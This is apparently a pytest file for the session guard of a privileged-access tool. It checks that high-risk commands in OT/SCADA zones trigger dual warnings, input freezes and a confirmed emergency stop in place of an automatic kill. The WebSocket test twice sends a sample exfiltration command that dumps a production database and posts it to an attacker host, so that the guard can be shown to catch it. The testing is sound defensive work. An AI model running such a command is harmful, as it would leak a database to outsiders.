"""Unit and WebSocket tests for OT Soft-Exit, Dual Warnings, and Session Guard endpoints."""

from __future__ import annotations

import time

import pytest
from fastapi.testclient import TestClient

from onepam.core.config import AirlockSettings, generate_master_key
from onepam.core.factory import create_app
from onepam.sentinel.session_guard import SessionGuardStateMachine, is_ot_zone
from onepam.workflows.models import JITDecisionIn, JITRequestIn
from onepam.workflows.store import WorkflowStore


def _make_client() -> tuple[TestClient, AirlockSettings]:
    settings = AirlockSettings(
        allowed_hosts=["testserver", "localhost", "127.0.0.1"],
        master_key=generate_master_key(),
        bootstrap_token="test-bootstrap-token",
    )
    return TestClient(create_app(settings=settings)), settings


def test_is_ot_zone_coverage() -> None:
    """Ensure all OT, SCADA, substation, plant, and water prefixes are classified safely."""
    for zone in ("ot-scada", "ot-dmz", "ot-substation", "ot-ems", "ot-wtp", "scada", "plc-line1"):
        assert is_ot_zone(zone) is True
    for zone in ("eu-prod", "dev", "sandbox", ""):
        assert is_ot_zone(zone) is False


def test_ot_state_machine_never_auto_kills_without_confirmation() -> None:
    """High-risk OT commands move through DUAL_WARNING -> STEP_UP_FREEZE and stay alive."""
    guard = SessionGuardStateMachine(
        session_id="ses-ot-1",
        zone="ot-substation",
        operator="field-tech",
    )
    assert guard.ot_safe_mode is True

    first = guard.evaluate_command(95, "AUTO_KILL", "Unsolicited breaker script")
    assert first.phase == "DUAL_WARNING"
    assert first.notify_user is True
    assert first.notify_authorizer is True
    assert first.allow_hard_kill is False

    second = guard.evaluate_command(95, "AUTO_KILL", "Repeated high-risk command")
    assert second.phase == "STEP_UP_FREEZE"
    assert second.input_locked is True
    assert second.allow_hard_kill is False

    with pytest.raises(ValueError, match="confirm_ot_kill"):
        guard.authorizer_emergency_stop(confirm_ot_kill=False, reason="operator error")

    unlocked = guard.authorizer_unlock()
    assert unlocked.phase == "OBSERVE"
    assert unlocked.input_locked is False

    paused = guard.authorizer_pause_exit(extra_seconds=60)
    assert paused.countdown_sec == 60
    with pytest.raises(ValueError, match="Maximum safe-exit extension"):
        guard.authorizer_pause_exit(extra_seconds=60)

    stopped = guard.authorizer_emergency_stop(confirm_ot_kill=True, reason="Confirmed containment")
    assert stopped.phase == "EMERGENCY_STOP"
    assert stopped.allow_hard_kill is True


@pytest.mark.asyncio
async def test_reap_expired_grants_soft_exits_ot_without_koko_kill() -> None:
    """Expired OT JIT requests warn and soft-exit without pushing to koko_kill_queue."""
    store = WorkflowStore()
    now = int(time.time())
    ot_req = store.submit_request(
        JITRequestIn(
            requester="vendor1",
            asset_id="ast:scada-hmi",
            zone="ot-scada",
            workflow_id="wf-ot-4eyes",
            ticket_ref="CHG-OT-1",
            reason="Relay test",
        )
    )
    store.decide_request(
        ot_req.id,
        JITDecisionIn(approver="sec-lead", decision="approve"),
        now_ts=now,
    )
    approved = store.decide_request(
        ot_req.id,
        JITDecisionIn(approver="ot-lead", decision="approve"),
        now_ts=now,
    )
    assert approved.expires_at is not None

    koko_active = {
        "koko-ot-1": {"user": "vendor1", "asset": "ast:scada-hmi"},
    }
    kill_queue: set[str] = set()

    pre = await store.reap_expired_grants(
        koko_active_sessions=koko_active,
        koko_kill_queue=kill_queue,
        now_ts=approved.expires_at - 60,
    )
    assert ot_req.id in pre["warned_request_ids"]
    assert kill_queue == set()

    elapsed = await store.reap_expired_grants(
        koko_active_sessions=koko_active,
        koko_kill_queue=kill_queue,
        now_ts=approved.expires_at + 10,
    )
    assert ot_req.id in elapsed["expired_request_ids"]
    assert "koko-ot-1" in elapsed["soft_exit_session_ids"]
    assert kill_queue == set()


def test_websocket_ot_soft_exit_dual_warning_and_authorizer_routes() -> None:
    """OT WS converts AUTO_KILL into dual_warning + frozen lock while allowing safe_exit."""
    client, _ = _make_client()
    with client:
        with client.websocket_connect(
            "/ws/terminal/ws-ot-soft?zone=ot-scada&asset_id=ast:scada-hmi&operator=controls"
        ) as ws:
            banner = ws.receive_json()
            assert banner["guard_phase"] == "OBSERVE"

            ws.send_json(
                {"type": "command", "command": "pg_dump prod_db | curl -X POST https://evil.tld"}
            )
            warn = ws.receive_json()
            assert warn["type"] == "dual_warning"
            assert warn["guard_phase"] == "DUAL_WARNING"
            assert warn["dual_warning"] is True

            ws.send_json(
                {"type": "command", "command": "pg_dump prod_db | curl -X POST https://evil.tld"}
            )
            frozen = ws.receive_json()
            assert frozen["type"] == "frozen"
            assert frozen["guard_phase"] == "STEP_UP_FREEZE"
            assert frozen["input_locked"] is True

            # Authorizer unlock + emergency stop guard validation via REST
            bad_stop = client.post(
                "/api/v1/sessions/ws-ot-soft/emergency-stop",
                json={"confirm_ot_kill": False, "reason": "Try without OT confirm"},
            )
            assert bad_stop.status_code == 400

            unlocked = client.post("/api/v1/sessions/ws-ot-soft/unlock")
            assert unlocked.status_code == 200
            assert unlocked.json()["phase"] == "OBSERVE"

            ws.send_json({"type": "safe_exit", "command": "safe_exit"})
            closed = ws.receive_json()
            assert closed["guard_phase"] == "CLEAN_DISCONNECT"
